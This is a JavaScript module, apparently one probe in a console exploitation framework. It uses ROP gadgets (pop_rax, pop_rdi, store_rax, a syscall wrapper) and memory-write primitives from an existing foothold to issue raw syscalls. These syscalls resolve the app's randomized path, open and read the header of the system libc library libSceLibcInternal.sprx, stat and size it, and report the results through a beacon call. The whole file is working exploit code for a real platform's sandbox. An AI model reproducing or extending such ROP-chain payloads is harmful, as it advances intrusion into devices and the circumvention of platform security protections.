// probe205 — read the libc library header (rewound) and confirm vnode identity.
//
//   round 0: randomized_path(0, pbuf, &len)
//   round 1: <app>/common/lib/libSceLibcInternal.sprx
//            open -> read(0x100) at offset 0 -> fstat -> lseek(END) -> close
const p205_SYS_OPEN = 5;
const p205_SYS_CLOSE = 6;
const p205_SYS_READ = 3;
const p205_SYS_FSTAT = 0xbd;
const p205_SYS_LSEEK = 0x1de;
const p205_SYS_RANDOMIZED_PATH = 0x25a;
const p205_O_RDONLY = 0;

globalThis.POC_ROUNDS = 2;
globalThis.POC_QUIET = false;

let p205_pbuf = 0;
let p205_lenptr = 0;
let p205_st = 0;
let p205_hdr = 0;
let p205_fd = 0;
let p205_size = 0;
let p205_open_ret = 0;
let p205_read_ret = 0;

function p205_u32(addr) {
  return stage_view.getUint32(addr - native_context.stage.backing, true);
}

function p205_u64(addr) {
  const off = addr - native_context.stage.backing;
  return BigInt(stage_view.getUint32(off, true)) | (BigInt(stage_view.getUint32(off + 4, true)) << 32n);
}

function p205_qword(text, index) {
  let v = 0n;
  for (let j = 0; j < 8; j++) {
    const c = index + j < text.length ? text.charCodeAt(index + j) : 0;
    v |= BigInt(c) << BigInt(8 * j);
  }
  return v;
}

function p205_write_string_raw(T, addr, text) {
  const words = [];
  for (let i = 0; i < text.length; i += 8) {
    words.push(T.pop_rax, p205_qword(text, i), T.pop_rdi, addr + i, T.store_rax);
  }
  return { raw: words, tag: 'path' };
}

function p205_call(T, rax, args) {
  const regs = [T.pop_rdi, T.pop_rsi, T.pop_rdx, T.pop_rcx, T.pop_r8, T.pop_r9];
  const raw = [T.pop_rax, rax];
  for (let i = 0; i < args.length; i++) raw.push(regs[i], args[i]);
  raw.push(T.syscall_wrapper);
  return raw;
}

function p205_fd_call(T, rax, rest) {
  const raw = [T.pop_rdi, p205_fd, T.mov_rax_ptr_rdi, T.mov_rdi_rax, T.pop_rax, rax];
  for (const word of rest) raw.push(word);
  raw.push(T.syscall_wrapper);
  return raw;
}

function poc_prepare() {
  p205_pbuf = malloc(0x100);
  p205_lenptr = malloc(8);
  p205_st = malloc(0x100);
  p205_hdr = malloc(0x100);
  p205_fd = malloc(8);
  p205_size = malloc(8);
  p205_open_ret = malloc(8);
  p205_read_ret = malloc(8);
  for (let i = 0; i < 0x100; i++) {
    write8(p205_pbuf + i, 0);
    write8(p205_st + i, 0);
    write8(p205_hdr + i, 0);
  }
  write64(p205_lenptr, 0x100);
  write64(p205_fd, 0);
  write64(p205_size, 0);
  write64(p205_open_ret, 0);
  write64(p205_read_ret, 0);

  globalThis.PROBE_OUTPUTS = [{ addr: p205_hdr, length: 0x40, tag: 'hdr' }];
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;

  if (round === 0) {
    return [
      { rax: p205_SYS_RANDOMIZED_PATH, address: T.syscall_wrapper, args: [0, p205_pbuf, p205_lenptr], tag: 'randomized_path' },
    ];
  }

  const len = p205_u32(p205_lenptr);
  const nul = len > 0 ? len - 1 : 10;
  const open_raw = p205_call(T, p205_SYS_OPEN, [p205_pbuf, p205_O_RDONLY]);
  open_raw.push(T.pop_rdi, p205_fd, T.store_rax);
  open_raw.push(T.pop_rdi, p205_open_ret, T.store_rax);

  return [
    p205_write_string_raw(T, p205_pbuf + nul, '/common/lib/libSceLibcInternal.sprx'),
    { raw: open_raw, tag: 'open_libc' },
    { raw: p205_fd_call(T, p205_SYS_READ, [T.pop_rsi, p205_hdr, T.pop_rdx, 0x100]), tag: 'read_hdr' },
    { raw: [T.pop_rdi, p205_read_ret, T.store_rax], tag: 'save_read' },
    { raw: p205_fd_call(T, p205_SYS_FSTAT, [T.pop_rsi, p205_st]), tag: 'fstat' },
    { raw: p205_fd_call(T, p205_SYS_LSEEK, [T.pop_rsi, 0, T.pop_rdx, 2]), tag: 'lseek_end' },
    { raw: [T.pop_rdi, p205_size, T.store_rax], tag: 'save_size' },
    { raw: p205_fd_call(T, p205_SYS_CLOSE, []), tag: 'close' },
  ];
}

function p205_magic() {
  let s = '';
  for (let i = 0; i < 8; i++) s += ('00' + stage_view.getUint8(p205_hdr - native_context.stage.backing + i).toString(16)).slice(-2);
  return s;
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 2;
}

function poc_finish() {
  beacon(
    'P205',
    `len=${p205_u32(p205_lenptr)}|open=0x${p205_u64(p205_open_ret).toString(16)}|read=0x${p205_u64(p205_read_ret).toString(16)}|size=0x${p205_u64(p205_size).toString(16)}|dev=0x${p205_u64(p205_st).toString(16)}|ino=0x${p205_u64(p205_st + 8).toString(16)}|magic=${p205_magic()}`,
  );
}
